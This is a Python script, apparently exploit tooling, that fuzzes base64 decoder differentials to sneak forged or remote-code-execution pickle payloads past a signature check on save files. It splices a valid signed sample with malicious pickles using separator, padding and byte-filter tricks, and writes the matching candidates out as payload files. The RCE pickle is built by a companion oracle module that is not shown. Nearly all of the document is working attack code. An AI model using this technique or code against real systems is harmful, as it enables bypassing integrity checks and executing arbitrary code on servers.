#!/usr/bin/env python3
"""Generate base64 parser-differential signed-save candidates.

This is an offline companion to live_logic_bypass_oracle.py. It does not try to
recover the signer key. It searches for b64-ish strings where one plausible
server-side decoder would MAC-check the known-valid sample pickle bytes, while
another plausible decoder would hand a forged/RCE pickle to pickle.loads.
"""
from __future__ import annotations

import base64
import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from dataclasses import asdict, dataclass
from pathlib import Path
from typing import Callable

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT = HERE / "b64-differential-output"
B64_ALPHABET = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/="


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def pad4(data: bytes) -> bytes:
    return data + b"=" * ((4 - len(data) % 4) % 4)


def decode_lenient(data: bytes) -> bytes:
    return base64.b64decode(data)


def decode_strict(data: bytes) -> bytes:
    return base64.b64decode(data, validate=True)


def decode_urlsafe(data: bytes) -> bytes:
    return base64.urlsafe_b64decode(pad4(data))


def b64_segments(data: bytes) -> list[bytes]:
    return [seg for seg in re.split(rb"[^A-Za-z0-9+/=]+", data) if seg]


def decode_first_segment(data: bytes) -> bytes:
    segs = b64_segments(data)
    if not segs:
        raise ValueError("no segment")
    return base64.b64decode(pad4(segs[0]))


def decode_last_segment(data: bytes) -> bytes:
    segs = b64_segments(data)
    if not segs:
        raise ValueError("no segment")
    return base64.b64decode(pad4(segs[-1]))


def decode_longest_segment(data: bytes) -> bytes:
    segs = b64_segments(data)
    if not segs:
        raise ValueError("no segment")
    return base64.b64decode(pad4(max(segs, key=len)))


def decode_before_first_padding(data: bytes) -> bytes:
    idx = data.find(b"=")
    if idx == -1:
        return base64.b64decode(pad4(data))
    # Keep the first padding run and discard everything after it.
    end = idx
    while end < len(data) and data[end : end + 1] == b"=":
        end += 1
    return base64.b64decode(data[:end])


def decode_after_last_padding(data: bytes) -> bytes:
    idx = data.rfind(b"=")
    if idx == -1:
        raise ValueError("no padding")
    tail = data[idx + 1 :]
    return base64.b64decode(pad4(tail))


def decode_utf8_ignore_then_lenient(data: bytes) -> bytes:
    filtered = data.decode("utf-8", "ignore").encode("ascii", "ignore")
    return base64.b64decode(filtered)


def decode_ascii_filter_then_lenient(data: bytes) -> bytes:
    filtered = bytes(ch for ch in data if ch in B64_ALPHABET)
    return base64.b64decode(filtered)


DECODERS: dict[str, Callable[[bytes], bytes]] = {
    "py_lenient_all": decode_lenient,
    "py_strict_all": decode_strict,
    "py_urlsafe_all": decode_urlsafe,
    "first_b64_segment": decode_first_segment,
    "last_b64_segment": decode_last_segment,
    "longest_b64_segment": decode_longest_segment,
    "before_first_padding": decode_before_first_padding,
    "after_last_padding": decode_after_last_padding,
    "utf8_ignore_then_lenient": decode_utf8_ignore_then_lenient,
    "ascii_filter_then_lenient": decode_ascii_filter_then_lenient,
}


@dataclass
class Candidate:
    label: str
    verifier_decoder: str
    loader_decoder: str
    loader_target: str
    b64ish_len: int
    b64ish_sha256: str
    body_len: int
    body_sha256: str
    body_file: str
    note: str


def eval_decoders(data: bytes) -> dict[str, str]:
    out: dict[str, str] = {}
    for name, decoder in DECODERS.items():
        try:
            decoded = decoder(data)
            out[name] = hashlib.sha256(decoded).hexdigest()
        except Exception as exc:
            out[name] = "ERR:" + type(exc).__name__
    return out


def variants(original_b64: bytes, forged_b64: bytes, rce_b64: bytes):
    seps = {
        "bang": b"!!!!",
        "newline": b"\n",
        "crlf": b"\r\n",
        "hash": b"####",
        "dot": b"....",
        "dash": b"----",
        "nul": b"\x00",
        "high80": b"\x80",
        "highff": b"\xff",
        "utf8_eacute": "é".encode("utf-8"),
    }
    targets = [("forged", forged_b64), ("rce", rce_b64)]
    for target_name, target_b64 in targets:
        for sep_name, sep in seps.items():
            yield f"orig_sep_{target_name}_{sep_name}", original_b64 + sep + target_b64, target_name
            yield f"{target_name}_sep_orig_{sep_name}", target_b64 + sep + original_b64, target_name
            yield f"orig_pad_sep_{target_name}_{sep_name}", original_b64 + b"==" + sep + target_b64, target_name
            yield f"{target_name}_pad_sep_orig_{sep_name}", target_b64 + b"==" + sep + original_b64, target_name
            yield f"orig_nopad_sep_{target_name}_{sep_name}", original_b64.rstrip(b"=") + sep + target_b64, target_name
            yield f"{target_name}_nopad_sep_orig_{sep_name}", target_b64.rstrip(b"=") + sep + original_b64, target_name
        positions = sorted(set([0, 4, 16, len(original_b64) // 2, max(0, len(original_b64) - 8), len(original_b64)]))
        for pos in positions:
            for sep_name, sep in seps.items():
                yield (
                    f"orig_splice_{target_name}_pos{pos}_{sep_name}",
                    original_b64[:pos] + sep + target_b64 + sep + original_b64[pos:],
                    target_name,
                )


def main() -> int:
    oracle = load_oracle()
    run_dir = OUT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = run_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)

    sample = oracle.SAMPLES[5]
    original_b64 = sample["b64"].encode("ascii")
    digest = sample["digest"].encode("ascii")
    original_raw = base64.b64decode(original_b64, validate=True)
    forged_raw = oracle.forged_pickle(sample)
    rce_raw = oracle.rce_pickle(sample)
    original_sha = hashlib.sha256(original_raw).hexdigest()
    forged_sha = hashlib.sha256(forged_raw).hexdigest()
    rce_sha = hashlib.sha256(rce_raw).hexdigest()
    target_shas = {"forged": forged_sha, "rce": rce_sha}

    candidates: list[Candidate] = []
    decoder_matrix = []
    for label, b64ish, target_name in variants(original_b64, base64.b64encode(forged_raw), base64.b64encode(rce_raw)):
        decoded = eval_decoders(b64ish)
        decoder_matrix.append({"label": label, "target": target_name, "decoded": decoded})
        verifiers = [name for name, sha in decoded.items() if sha == original_sha]
        loaders = [name for name, sha in decoded.items() if sha == target_shas[target_name]]
        for verifier in verifiers:
            for loader in loaders:
                if verifier == loader:
                    continue
                body = binascii.hexlify(b64ish + digest)
                safe_label = re.sub(r"[^A-Za-z0-9_.-]+", "_", f"{label}__v_{verifier}__l_{loader}")[:180]
                path = payload_dir / f"{safe_label}.bak"
                path.write_bytes(body)
                candidates.append(
                    Candidate(
                        label=label,
                        verifier_decoder=verifier,
                        loader_decoder=loader,
                        loader_target=target_name,
                        b64ish_len=len(b64ish),
                        b64ish_sha256=hashlib.sha256(b64ish).hexdigest(),
                        body_len=len(body),
                        body_sha256=hashlib.sha256(body).hexdigest(),
                        body_file=str(path.relative_to(HERE)),
                        note="trailing digest is README sample 5's valid digest over the original pickle",
                    )
                )

    result = {
        "sample": 5,
        "original_raw_sha256": original_sha,
        "forged_raw_sha256": forged_sha,
        "rce_raw_sha256": rce_sha,
        "decoder_names": sorted(DECODERS),
        "candidate_count": len(candidates),
        "candidates": [asdict(c) for c in candidates],
        "decoder_matrix": decoder_matrix[:500],
    }
    (run_dir / "decoder_pair_candidates.json").write_text(json.dumps(result, ensure_ascii=False, indent=2), encoding="utf-8")

    lines = [
        "# b64_decoder_pair_fuzzer",
        "",
        f"candidate_count: {len(candidates)}",
        f"payload_dir: `{payload_dir}`",
        "",
    ]
    by_pair: dict[str, int] = {}
    for c in candidates:
        key = f"{c.verifier_decoder} -> {c.loader_decoder} ({c.loader_target})"
        by_pair[key] = by_pair.get(key, 0) + 1
    lines.append("## Decoder Pairs")
    for key, count in sorted(by_pair.items()):
        lines.append(f"- `{key}`: {count}")
    lines.append("")
    lines.append("## First 30 Payloads")
    for c in candidates[:30]:
        lines.append(
            f"- `{c.label}` verifier=`{c.verifier_decoder}` loader=`{c.loader_decoder}` "
            f"target=`{c.loader_target}` file=`{c.body_file}`"
        )
    (run_dir / "summary.md").write_text("\n".join(lines) + "\n", encoding="utf-8")
    print("\n".join(lines))
    return 0 if candidates else 1


if __name__ == "__main__":
    raise SystemExit(main())
